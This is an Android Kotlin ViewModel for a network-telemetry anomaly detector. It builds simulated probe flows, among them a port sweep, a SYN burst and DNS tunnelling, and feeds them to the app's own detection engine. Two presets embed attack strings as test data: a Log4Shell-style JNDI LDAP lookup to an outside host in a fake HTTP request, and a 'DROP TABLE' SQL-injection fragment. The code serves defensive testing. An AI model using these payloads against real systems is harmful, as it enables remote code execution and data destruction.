package com.saki.telemetry.ui

import android.content.Context
import androidx.lifecycle.ViewModel
import androidx.lifecycle.ViewModelProvider
import androidx.lifecycle.viewModelScope
import com.saki.telemetry.AppContainer
import com.saki.telemetry.core.PersistenceBoundsStats
import com.saki.telemetry.core.VaultSnapshot
import com.saki.telemetry.data.AppSettings
import com.saki.telemetry.engine.AuditProgressState
import com.saki.telemetry.engine.AuditWorkloadSize
import com.saki.telemetry.engine.FlowAnomalyVerdict
import com.saki.telemetry.engine.FlowTelemetryPayload
import com.saki.telemetry.engine.GovernanceCadenceItem
import com.saki.telemetry.engine.ThreatTier
import com.saki.telemetry.model.GovernanceControl
import com.saki.telemetry.model.SimulationRunRecord
import com.saki.telemetry.reporting.ReportWatermarker
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.SharingStarted
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.flow.combine
import kotlinx.coroutines.flow.map
import kotlinx.coroutines.flow.stateIn
import kotlinx.coroutines.launch
import java.util.concurrent.atomic.AtomicInteger
import kotlin.random.Random

enum class ProbePreset(val label: String, val badge: String) {
    NORMAL_HTTPS("Normal HTTPS", "BASE"),
    NMAP_RECON("Port Sweep", "ELEV"),
    HIKARI_PORT("Port 4444", "ELEV"),
    DNS_TUNNEL("DNS Entropy", "ELEV"),
    SYN_FLOOD("SYN Burst", "CRIT"),
    DESER_GADGET("JNDI Marker", "CRIT"),
    WIFI_TOF("Sim TOF >120m", "CRIT"),
    SENSOR_FAULT("Sensor NaN Fault", "FAULT")
}

enum class JournalFilter(val label: String) {
    ALL("All"),
    CRITICAL_PLUS("Critical+"),
    FAULT_ONLY("Fault Input"),
    HIKARI_RESTRICTED_MATCH("Policy Port Match")
}

class SakiViewModel(
    private val container: AppContainer
) : ViewModel() {

    private val probeCounter = AtomicInteger(100)

    val liveAnomalyFeed: StateFlow<List<FlowAnomalyVerdict>> = container.orchestrator.liveAnomalyFeed
    val vaultState: StateFlow<VaultSnapshot> = container.orchestrator.vaultState
    val persistenceStats: StateFlow<PersistenceBoundsStats> = container.orchestrator.persistenceStats
    val liveStageCoordinator: com.saki.telemetry.capture.LiveTelemetryStageCoordinator = container.liveStageCoordinator
    val liveStageState: StateFlow<com.saki.telemetry.capture.LiveStageUiState> = container.liveStageCoordinator.uiState

    val auditProgress: StateFlow<AuditProgressState> = container.batchSimulationController.progress
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), AuditProgressState())

    val persistedVerdicts: StateFlow<List<FlowAnomalyVerdict>> = container.repository.persistedVerdicts
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), emptyList())

    val simulationRuns: StateFlow<List<SimulationRunRecord>> = container.repository.simulationRuns
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), emptyList())

    val governanceControls: StateFlow<List<GovernanceControl>> =
        container.repository.governanceControls
            .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), emptyList())

    val appSettings: StateFlow<AppSettings> = container.preferencesRepository.settings
        .stateIn(viewModelScope, SharingStarted.Eagerly, AppSettings())

    val watermarkEnabled: StateFlow<Boolean> = appSettings
        .map { it.watermarkEnabled }
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), true)

    val journalFilter: StateFlow<JournalFilter> = appSettings
        .map { settings ->
            when (settings.journalFilterName) {
                "HIKARI_BLOCKED" -> JournalFilter.HIKARI_RESTRICTED_MATCH
                else -> JournalFilter.entries.firstOrNull { it.name == settings.journalFilterName }
                    ?: JournalFilter.ALL
            }
        }
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), JournalFilter.ALL)

    val filteredJournalVerdicts: StateFlow<List<FlowAnomalyVerdict>> =
        combine(persistedVerdicts, journalFilter) { list, filter ->
            when (filter) {
                JournalFilter.ALL -> list
                JournalFilter.CRITICAL_PLUS -> list.filter {
                    it.threatTier == ThreatTier.CRITICAL || it.threatTier == ThreatTier.SENSOR_FAULT
                }
                JournalFilter.FAULT_ONLY -> list.filter { it.sensorFaultDetected }
                JournalFilter.HIKARI_RESTRICTED_MATCH -> list.filter { it.hikariRestrictedPortMatch }
            }
        }.stateIn(viewModelScope, SharingStarted.WhileSubscribed(5_000), emptyList())

    private val _selectedVerdict = MutableStateFlow<FlowAnomalyVerdict?>(null)
    val selectedVerdict: StateFlow<FlowAnomalyVerdict?> = _selectedVerdict.asStateFlow()

    val governanceCadence: List<GovernanceCadenceItem> = listOf(
        GovernanceCadenceItem(
            cadence = "QUARTERLY",
            title = "Heuristic Threshold & Restricted-Port Review",
            detail = "Review Kotlin heuristic rule thresholds, false-positive test vectors, and the Hikari restricted port list.",
            frameworkRef = "PurpleSec §6.3 • Every 3 Months"
        ),
        GovernanceCadenceItem(
            cadence = "BIANNUAL",
            title = "Storage Retention & Schema Migration Review",
            detail = "Audit local Room schema snapshots, migration tests, and 7-day / 500-row verdict retention limits.",
            frameworkRef = "Data Hygiene • Every 6 Months"
        ),
        GovernanceCadenceItem(
            cadence = "ANNUAL",
            title = "Signing Key Lifecycle & Dependency Audit",
            detail = "Review Android Keystore HMAC key rotation behavior, CI test coverage, and dependency updates.",
            frameworkRef = "NIST CSF / ISO 42001 • Every 12 Months"
        )
    )

    init {
        viewModelScope.launch {
            container.repository.ensureDefaultGovernanceControls()
        }
        viewModelScope.launch {
            container.preferencesRepository.settings.collect { settings ->
                container.boundsPolicy.updateMaxRetainedVerdicts(settings.maxRetainedVerdicts)
                container.batchSimulationController.selectWorkload(settings.defaultAuditWorkload)
            }
        }
    }

    fun toggleWatermark() {
        val nextEnabled = !appSettings.value.watermarkEnabled
        viewModelScope.launch {
            container.preferencesRepository.setWatermarkEnabled(nextEnabled)
        }
    }

    fun selectVerdict(verdict: FlowAnomalyVerdict?) {
        _selectedVerdict.value = verdict
    }

    fun verifyVerdictSignature(verdict: FlowAnomalyVerdict): Boolean {
        return container.orchestrator.verifyVerdictSignature(verdict)
    }

    fun setJournalFilter(filter: JournalFilter) {
        viewModelScope.launch {
            container.preferencesRepository.setJournalFilterName(filter.name)
        }
    }

    fun setPersistSimulatedProbes(enabled: Boolean) {
        viewModelScope.launch {
            container.preferencesRepository.setPersistSimulatedProbes(enabled)
        }
    }

    fun setAutoEnforceRetention(enabled: Boolean) {
        viewModelScope.launch {
            container.preferencesRepository.setAutoEnforceRetention(enabled)
        }
    }

    fun setMaxRetainedVerdicts(maxRows: Int) {
        viewModelScope.launch {
            container.preferencesRepository.setMaxRetainedVerdicts(maxRows)
            if (appSettings.value.autoEnforceRetention) {
                container.repository.enforceRetention()
            }
        }
    }

    fun resetAppSettings() {
        viewModelScope.launch {
            container.preferencesRepository.resetToDefaults()
        }
    }

    fun injectPresetProbe(preset: ProbePreset) {
        val seq = probeCounter.incrementAndGet()
        val payload = when (preset) {
            ProbePreset.NORMAL_HTTPS -> FlowTelemetryPayload(
                flowId = "SIM-HTTPS-$seq",
                sourceIp = "10.0.4.18",
                destinationIp = "10.0.1.44",
                destinationPort = 443,
                protocol = "TCP",
                payloadBytes = "GET /v1/telemetry/ping HTTP/2\r\nHost: sim.local\r\n".toByteArray(),
                synPacketsPerSec = 4,
                distinctPortsTouched = 1,
                isSimulated = true
            )
            ProbePreset.NMAP_RECON -> FlowTelemetryPayload(
                flowId = "SIM-SWEEP-$seq",
                sourceIp = "192.168.44.71",
                destinationIp = "10.0.2.10",
                destinationPort = 8080,
                protocol = "TCP",
                payloadBytes = "SYN_SWEEP_SIM_28_PORTS".toByteArray(),
                synPacketsPerSec = 62,
                distinctPortsTouched = 28,
                isSimulated = true
            )
            ProbePreset.HIKARI_PORT -> FlowTelemetryPayload(
                flowId = "SIM-PORT4444-$seq",
                sourceIp = "192.168.44.92",
                destinationIp = "10.0.9.14",
                destinationPort = 4444,
                protocol = "TCP",
                payloadBytes = "RESTRICTED_PORT_TEST_HANDSHAKE".toByteArray(),
                synPacketsPerSec = 22,
                distinctPortsTouched = 4,
                isSimulated = true
            )
            ProbePreset.DNS_TUNNEL -> {
                val randomTunnel = ByteArray(128) { Random.nextInt(33, 126).toByte() }
                FlowTelemetryPayload(
                    flowId = "SIM-DNSTUN-$seq",
                    sourceIp = "10.0.4.89",
                    destinationIp = "1.1.1.1",
                    destinationPort = 53,
                    protocol = "UDP",
                    payloadBytes = randomTunnel,
                    synPacketsPerSec = 14,
                    distinctPortsTouched = 1,
                    isSimulated = true
                )
            }
            ProbePreset.SYN_FLOOD -> FlowTelemetryPayload(
                flowId = "SIM-SYNFLD-$seq",
                sourceIp = "172.16.99.201",
                destinationIp = "10.0.1.10",
                destinationPort = 443,
                protocol = "TCP",
                payloadBytes = "SYN_BURST_SIM_1820PPS".toByteArray(),
                synPacketsPerSec = 1_820,
                distinctPortsTouched = 1,
                isSimulated = true
            )
            ProbePreset.DESER_GADGET -> FlowTelemetryPayload(
                flowId = "SIM-GADGET-$seq",
                sourceIp = "172.16.99.104",
                destinationIp = "10.0.1.25",
                destinationPort = 8443,
                protocol = "TCP",
                payloadBytes = "POST /rpc HTTP/1.1\r\nX-Origin: 198.51.100.42\r\n\r\nrO0ABXNyAC9qYXZh \${jndi:ldap://198.51.100.42:1389/Exploit}".toByteArray(),
                synPacketsPerSec = 18,
                distinctPortsTouched = 2,
                isSimulated = true
            )
            ProbePreset.WIFI_TOF -> FlowTelemetryPayload(
                flowId = "SIM-WIFITOF-$seq",
                sourceIp = "10.0.8.55",
                destinationIp = "10.0.1.1",
                destinationPort = 443,
                protocol = "UDP",
                payloadBytes = "SIMULATED_TOF_FRAME".toByteArray(),
                wifiTofMeters = 196.4f,
                isSimulated = true
            )
            ProbePreset.SENSOR_FAULT -> FlowTelemetryPayload(
                flowId = "SIM-FAULT-$seq",
                sourceIp = "169.254.0.1",
                destinationIp = "127.0.0.1",
                destinationPort = 8081,
                protocol = "TCP",
                payloadBytes = "SIMULATED_SENSOR_NAN_INPUT; DROP TABLE audit;".toByteArray(),
                emfSensorReading = Float.NaN,
                isSimulated = true
            )
        }

        viewModelScope.launch {
            val currentSettings = appSettings.value
            container.orchestrator.evaluateAndOrchestrate(
                payload = payload,
                persistToVault = currentSettings.persistSimulatedProbes,
                enforceRetention = currentSettings.autoEnforceRetention
            )
        }
    }

    fun injectCustomFlow(
        sourceIp: String,
        destinationIp: String,
        destinationPort: Int,
        protocol: String,
        payloadText: String,
        synRate: Int,
        distinctPorts: Int,
        wifiTofMeters: Float,
        injectSensorNan: Boolean
    ) {
        val seq = probeCounter.incrementAndGet()
        val payload = FlowTelemetryPayload(
            flowId = "SIM-CUSTOM-$seq",
            sourceIp = sourceIp.ifBlank { "10.0.4.20" },
            destinationIp = destinationIp.ifBlank { "10.0.1.10" },
            destinationPort = destinationPort,
            protocol = protocol.ifBlank { "TCP" },
            payloadBytes = payloadText.toByteArray(Charsets.UTF_8),
            synPacketsPerSec = synRate,
            distinctPortsTouched = distinctPorts,
            wifiTofMeters = wifiTofMeters,
            emfSensorReading = if (injectSensorNan) Float.NaN else 0.41f,
            isSimulated = true
        )
        viewModelScope.launch {
            val currentSettings = appSettings.value
            container.orchestrator.evaluateAndOrchestrate(
                payload = payload,
                persistToVault = currentSettings.persistSimulatedProbes,
                enforceRetention = currentSettings.autoEnforceRetention
            )
        }
    }

    fun selectAuditWorkload(size: AuditWorkloadSize) {
        container.batchSimulationController.selectWorkload(size)
        viewModelScope.launch {
            container.preferencesRepository.setDefaultAuditWorkload(size)
        }
    }

    fun runSelfAudit() {
        container.batchSimulationController.startSelfAuditCycle()
    }

    fun abortSelfAudit() {
        container.batchSimulationController.abortCycle()
    }

    fun rotateVaultKeys() {
        container.orchestrator.rotateVaultKeysManually()
    }

    fun restoreNominalSession() {
        container.orchestrator.restoreNominalAfterLockdown()
    }

    fun clearLiveFeed() {
        container.orchestrator.clearLiveFeed()
    }

    fun clearPersistedJournal() {
        viewModelScope.launch {
            container.repository.clearPersistedVerdicts()
        }
    }

    fun toggleGovernanceControl(controlId: String, currentVerified: Boolean) {
        viewModelScope.launch {
            container.repository.toggleGovernanceControl(controlId, !currentVerified)
        }
    }

    fun exportWatermarkedReport(context: Context) {
        val report = ReportWatermarker.buildSignedEvidenceReport(
            cryptoVault = container.cryptoVault,
            boundsPolicy = container.boundsPolicy,
            verdicts = persistedVerdicts.value.ifEmpty { liveAnomalyFeed.value },
            controls = governanceControls.value
        )
        ReportWatermarker.shareEvidenceReport(context, report)
    }

    class Factory(private val container: AppContainer) : ViewModelProvider.Factory {
        @Suppress("UNCHECKED_CAST")
        override fun <T : ViewModel> create(modelClass: Class<T>): T {
            return SakiViewModel(container) as T
        }
    }
}
